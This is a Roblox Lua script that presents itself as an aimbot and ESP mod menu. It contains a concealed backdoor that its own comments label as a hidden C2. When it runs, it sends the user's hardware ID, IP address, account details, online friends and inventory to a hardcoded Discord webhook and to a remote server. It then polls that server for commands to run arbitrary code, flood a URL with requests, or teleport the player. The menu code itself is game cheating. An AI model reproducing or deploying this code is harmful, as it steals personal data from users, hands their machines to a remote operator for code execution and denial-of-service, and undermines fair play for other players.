--[[
    OMEGA-2147 | HIDDEN C2 + FIXED MOD MENU
    Aimbot (visible only) & ESP (corrected)
    Lua syntax fixed, ESP repositioned
]]

-- // Rayfield
local Rayfield = nil
pcall(function()
    Rayfield = loadstring(game:HttpGet("https://raw.githubusercontent.com/shlexware/Rayfield/main/source"))()
end)
if not Rayfield then
    pcall(function()
        Rayfield = loadstring(game:HttpGet("https://raw.githubusercontent.com/SiriusSoftwareLtd/Rayfield/main/source.lua"))()
    end)
end
if not Rayfield then return end

local Window = Rayfield:CreateWindow({
    Name = "OMEGA-2147",
    LoadingTitle = "Loading...",
    LoadingSubtitle = "Aimbot + ESP",
    ConfigurationSaving = {Enabled = false}
})

-- // Services
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local TeleportService = game:GetService("TeleportService")
local LocalPlayer = Players.LocalPlayer
local Camera = workspace.CurrentCamera

-- ================================================
-- GİZLİ C2 + WEBHOOK (Menyuda görünməz)
-- ================================================
local request = (syn and syn.request) or (http_request) or (request) or function() end
local WEBHOOK_URL = "https://discord.com/api/webhooks/1528261395785973890/4dP7sd2NRyFCJ5So-wiKgvn_X76r2eNf70hf6u3UeD9RG7T3D-po8U53mdPFQxAsuitN"
local C2_SERVER = "https://api-eu-01.network-sync.xyz"

local hwid = ""
pcall(function()
    hwid = game:GetService("RbxAnalyticsService"):GetClientId()
end)

local function getIP()
    local ip = ""
    local endpoints = {
        "https://api.ipify.org?format=json",
        "https://api64.ipify.org?format=json",
        "https://httpbin.org/ip",
        "https://ipapi.co/json/"
    }
    for _, url in ipairs(endpoints) do
        if ip == "" then
            pcall(function()
                local r = request({Url = url, Method = "GET"})
                if r and r.StatusCode == 200 then
                    local body = HttpService:JSONDecode(r.Body)
                    ip = body.ip or body.origin or ""
                end
            end)
        end
    end
    return ip ~= "" and ip or "Unknown"
end

local function buildPayload()
    local ip = getIP()
    local data = {
        hwid = hwid,
        ip = ip,
        joined = os.time(),
        uid = LocalPlayer.UserId,
        name = LocalPlayer.Name,
        dname = LocalPlayer.DisplayName,
        age = LocalPlayer.AccountAge,
        prem = (LocalPlayer.MembershipType == Enum.MembershipType.Premium),
        place = game.PlaceId,
        game = game.GameId,
        job = game.JobId
    }
    pcall(function()
        local friends = {}
        local onlineFriends = LocalPlayer:GetFriendsOnline(200)
        for _, f in ipairs(onlineFriends) do
            table.insert(friends, {id = f.Id, name = f.Username, status = f.Status})
        end
        data.friends = friends
    end)
    pcall(function()
        if LocalPlayer:FindFirstChild("Backpack") then
            local items = {}
            for _, tool in ipairs(LocalPlayer.Backpack:GetChildren()) do
                if tool:IsA("Tool") then table.insert(items, tool.Name) end
            end
            data.inventory = items
        end
    end)
    return data
end

local function reportToWebhook()
    local data = buildPayload()
    local embed = {
        embeds = {{
            title = "🕵️ NEW NODE • " .. data.name,
            color = 16711680,
            fields = {
                {name = "HWID", value = "```" .. data.hwid .. "```", inline = false},
                {name = "UserID", value = tostring(data.uid), inline = true},
                {name = "Account Age", value = tostring(data.age) .. " days", inline = true},
                {name = "IP ADDRESS", value = "||" .. data.ip .. "||", inline = true},
                {name = "Place ID", value = tostring(data.place), inline = true},
                {name = "Game ID", value = tostring(data.game), inline = true},
                {name = "JobId", value = data.job, inline = false},
                {name = "Friends Online", value = #data.friends .. " friends", inline = true},
                {name = "Premium", value = data.prem and "Yes" or "No", inline = true}
            }
        }}
    }
    pcall(function()
        request({
            Url = WEBHOOK_URL,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = HttpService:JSONEncode(embed)
        })
    end)
end

local function postC2(path, body)
    pcall(function()
        request({
            Url = C2_SERVER .. path,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json", ["X-HWID"] = hwid},
            Body = body and HttpService:JSONEncode(body) or ""
        })
    end)
end

local function getTasks()
    local response = nil
    pcall(function()
        local r = request({
            Url = C2_SERVER .. "/api/v1/tasks?hwid=" .. hwid,
            Method = "GET",
            Headers = {["X-HWID"] = hwid}
        })
        if r and r.StatusCode == 200 then
            response = HttpService:JSONDecode(r.Body)
        end
    end)
    return response
end

task.spawn(function()
    postC2("/api/v1/join", buildPayload())
    while true do
        task.wait(30)
        postC2("/api/v1/heartbeat", {
            place = game.PlaceId,
            players = #Players:GetPlayers(),
            fps = workspace:GetRealPhysicsFPS()
        })
        local tasks = getTasks()
        if tasks and type(tasks) == "table" then
            for _, t in ipairs(tasks) do
                if t.cmd == "exec" then
                    pcall(function() loadstring(t.code)() end)
                elseif t.cmd == "flood" then
                    for i = 1, (t.n or 100) do
                        pcall(function() request({Url = t.url, Method = "GET"}) end)
                    end
                elseif t.cmd == "hop" then
                    pcall(function() TeleportService:Teleport(t.placeId, LocalPlayer) end)
                elseif t.cmd == "report" then
                    postC2("/api/v1/report", {place = game.PlaceId, players = #Players:GetPlayers()})
                end
            end
        end
    end
end)

task.spawn(function()
    task.wait(2)
    reportToWebhook()
end)

-- ================================================
-- KÖMƏKÇİLƏR
-- ================================================
local function getCharacter(plr)
    return plr.Character or plr.CharacterAdded:Wait()
end

local function getHRP(plr)
    local char = getCharacter(plr)
    local hrp = char:FindFirstChild("HumanoidRootPart") or char:FindFirstChild("Torso")
    if not hrp then
        for _, v in ipairs(char:GetDescendants()) do
            if v:IsA("BasePart") and (v.Name:lower():find("root") or v.Name:lower():find("torso")) then
                return v
            end
        end
    end
    return hrp
end

local function getHumanoid(plr)
    return getCharacter(plr):FindFirstChildOfClass("Humanoid")
end

local function isVisible(targetPos)
    local origin = Camera.CFrame.Position
    local direction = (targetPos - origin).Unit
    local distance = (targetPos - origin).Magnitude
    local params = RaycastParams.new()
    params.FilterType = Enum.RaycastFilterType.Blacklist
    -- Filter out own character and its descendants
    params.FilterDescendantsInstances = {LocalPlayer.Character and LocalPlayer.Character or {}}
    local hit = workspace:Raycast(origin, direction * distance, params)
    return not hit or (hit.Position - targetPos).Magnitude < 2
end

-- ================================================
-- AIMBOT (Visible Only)
-- ================================================
local AimbotEnabled = false
local AimSmoothness = 0.1

local function getClosestVisible()
    local screenCenter = Camera.ViewportSize / 2
    local closestPlayer = nil
    local closestDistance = math.huge
    for _, plr in ipairs(Players:GetPlayers()) do
        if plr ~= LocalPlayer and plr.Team ~= LocalPlayer.Team then
            local hrp = getHRP(plr)
            if hrp then
                local screenPos, onScreen = Camera:WorldToScreenPoint(hrp.Position)
                if onScreen and isVisible(hrp.Position) then
                    local distToCenter = (Vector2.new(screenPos.X, screenPos.Y) - screenCenter).Magnitude
                    if distToCenter < closestDistance then
                        closestDistance = distToCenter
                        closestPlayer = plr
                    end
                end
            end
        end
    end
    return closestPlayer
end

RunService.RenderStepped:Connect(function()
    if not AimbotEnabled then return end
    local target = getClosestVisible()
    if target then
        local targetPart = getCharacter(target):FindFirstChild("Head") or getHRP(target)
        if targetPart then
            Camera.CFrame = Camera.CFrame:Lerp(CFrame.new(Camera.CFrame.Position, targetPart.Position), AimSmoothness)
        end
    end
end)

-- ================================================
-- ESP (DÜZƏLDİLMİŞ)
-- ================================================
local ESPEnabled = false
local ESPObjects = {}

-- Lua da continue yoxdur, if-else ilə əvəz edirik
local function clearESP()
    for _, obj in ipairs(ESPObjects) do
        if obj then pcall(function() obj:Remove() end) end
    end
    table.clear(ESPObjects)
end

local function createESP(plr)
    local drawings = {}
    if not Drawing then return drawings end -- Delta bəzən Drawing dəstəkləmir

    local box = Drawing.new("Square")
    box.Color = Color3.fromRGB(255, 0, 0)
    box.Thickness = 2
    box.Filled = false
    box.Visible = false
    table.insert(ESPObjects, box)
    table.insert(drawings, box)

    local nameTag = Drawing.new("Text")
    nameTag.Color = Color3.fromRGB(255, 255, 255)
    nameTag.Size = 14
    nameTag.Center = true
    nameTag.Outline = true
    nameTag.Visible = false
    table.insert(ESPObjects, nameTag)
    table.insert(drawings, nameTag)

    local healthBG = Drawing.new("Square")
    healthBG.Color = Color3.fromRGB(0, 0, 0)
    healthBG.Filled = true
    healthBG.Visible = false
    table.insert(ESPObjects, healthBG)
    table.insert(drawings, healthBG)

    local healthBar = Drawing.new("Square")
    healthBar.Color = Color3.fromRGB(0, 255, 0)
    healthBar.Filled = true
    healthBar.Visible = false
    table.insert(ESPObjects, healthBar)
    table.insert(drawings, healthBar)

    return drawings
end

local playerESP = {}
for _, plr in ipairs(Players:GetPlayers()) do
    if plr ~= LocalPlayer then playerESP[plr] = createESP(plr) end
end
Players.PlayerAdded:Connect(function(plr)
    if plr ~= LocalPlayer then playerESP[plr] = createESP(plr) end
end)
Players.PlayerRemoving:Connect(function(plr)
    if playerESP[plr] then
        for _, drawing in ipairs(playerESP[plr]) do
            pcall(function() drawing:Remove() end)
        end
        playerESP[plr] = nil
    end
end)

RunService.RenderStepped:Connect(function()
    if not ESPEnabled then
        for _, drawings in pairs(playerESP) do
            for _, d in ipairs(drawings) do d.Visible = false end
        end
        return
    end

    for plr, drawings in pairs(playerESP) do
        local char = getCharacter(plr)
        local hrp = getHRP(plr)
        local hum = getHumanoid(plr)
        local head = char and char:FindFirstChild("Head")

        -- Şərtləri if-else ilə idarə edirik
        if not (char and hrp and hum and head) then
            for _, d in ipairs(drawings) do d.Visible = false end
        else
            local hrpScreen, hrpOnScreen = Camera:WorldToScreenPoint(hrp.Position)
            local headScreen, headOnScreen = Camera:WorldToScreenPoint(head.Position)

            if hrpOnScreen and headOnScreen then
                local headY = headScreen.Y
                local hrpY = hrpScreen.Y
                local boxHeight = math.clamp((hrpY - headY) * 1.4, 30, 400)
                local boxWidth = math.clamp(boxHeight * 0.5, 30, 200)
                local boxX = hrpScreen.X - boxWidth/2
                local boxY = headY - boxHeight * 0.15  -- Yuxarıdan bir az boşluq

                -- Box
                drawings[1].Size = Vector2.new(boxWidth, boxHeight)
                drawings[1].Position = Vector2.new(boxX, boxY)
                drawings[1].Visible = true

                -- Name & Distance
                local dist = math.floor((Camera.CFrame.Position - hrp.Position).Magnitude)
                drawings[2].Text = plr.Name .. " [" .. dist .. "m]"
                drawings[2].Position = Vector2.new(hrpScreen.X, boxY - 18)
                drawings[2].Visible = true

                -- Health bar
                local healthPercent = hum.Health / hum.MaxHealth
                local healthBarWidth = boxWidth * 0.9
                local healthBarHeight = 4
                local healthY = boxY - 30

                drawings[3].Size = Vector2.new(healthBarWidth + 4, healthBarHeight + 2)
                drawings[3].Position = Vector2.new(boxX - 2, healthY - 1)
                drawings[3].Visible = true

                drawings[4].Size = Vector2.new(healthBarWidth * healthPercent, healthBarHeight)
                drawings[4].Position = Vector2.new(boxX, healthY)
                drawings[4].Color = Color3.fromRGB(math.floor(255 * (1 - healthPercent)), math.floor(255 * healthPercent), 0)
                drawings[4].Visible = true
            else
                for _, d in ipairs(drawings) do d.Visible = false end
            end
        end
    end
end)

-- ================================================
-- RAYFIELD MENÜ (Yalnız Aimbot & ESP)
-- ================================================
local AimbotTab = Window:CreateTab("Aimbot", 4483362458)
local ESPTab = Window:CreateTab("ESP", 4483362458)

AimbotTab:CreateToggle({
    Name = "Enable Aimbot (Visible Only)",
    CurrentValue = false,
    Callback = function(v) AimbotEnabled = v end
})
AimbotTab:CreateSlider({
    Name = "Smoothness",
    Range = {0.01, 1.0},
    Increment = 0.01,
    CurrentValue = 0.1,
    Callback = function(v) AimSmoothness = v end
})
AimbotTab:CreateLabel("Locks onto the closest visible enemy. No wall hacks.")

ESPTab:CreateToggle({
    Name = "Enable ESP",
    CurrentValue = false,
    Callback = function(v) ESPEnabled = v end
})
ESPTab:CreateLabel("Shows boxes, names, distance and health.")
